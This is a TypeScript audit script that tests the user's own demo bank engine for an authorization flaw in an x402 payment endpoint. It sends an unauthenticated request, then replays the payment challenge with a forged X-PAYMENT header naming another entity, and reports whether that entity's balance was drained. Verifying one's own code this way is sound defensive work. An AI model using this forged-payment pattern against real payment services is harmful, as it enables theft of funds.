/**
 * Adversarial audit: unauthenticated x402 drain test.
 * This is a security verification of the user's own codebase.
 */
import { AbundanceBankEngine } from '../src/bank/engine.js';
import { createBankRouter } from '../src/routes/bank.js';

async function main() {
  const bank = AbundanceBankEngine.withDemoState();
  const app = createBankRouter(bank);

  const beforeBalance = bank.getSnapshot().entities.find((e) => e.id === 'ent-helios-aic')!.tusd8BalanceMicro;
  const before = { tusd8BalanceMicro: beforeBalance }; // copy scalar to avoid live-reference aliasing
  console.log('BEFORE balance (micro-tUSD8):', before.tusd8BalanceMicro);

  // UNAUTHENTICATED request — no Authorization header, no API key, no CSRF token
  const unpaid = await app.request('/api/x402/resource/mkt-charge-bay-12');
  console.log('Step 1 status (expect 402):', unpaid.status);
  const challenge = JSON.parse(unpaid.headers.get('X-PAYMENT-REQUIRED')!);

  const paid = await app.request('/api/x402/resource/mkt-charge-bay-12', {
    headers: {
      'X-PAYMENT': JSON.stringify({
        paymentId: challenge.paymentId,
        entityId: 'ent-helios-aic',
        agentId: 'agt-amr-07',
        settlementMode: 'sandbox',
      }),
    },
  });
  console.log('Step 2 status:', paid.status);
  const body = (await paid.json()) as any;
  console.log('Step 2 settled:', body.settled, '| txHash:', body.receipt?.txHash?.slice(0, 18) + '...');

  const after = bank.getSnapshot().entities.find((e) => e.id === 'ent-helios-aic')!;
  console.log('AFTER balance (micro-tUSD8):', after.tusd8BalanceMicro);
  console.log('DRAINED:', before.tusd8BalanceMicro - after.tusd8BalanceMicro);
  console.log(
    before.tusd8BalanceMicro > after.tusd8BalanceMicro
      ? '\n*** VULNERABILITY CONFIRMED: unauthenticated caller moved entity funds ***'
      : '\nNo drain detected.'
  );
}

main().catch((e) => {
  console.error('audit error:', e);
  process.exit(1);
});
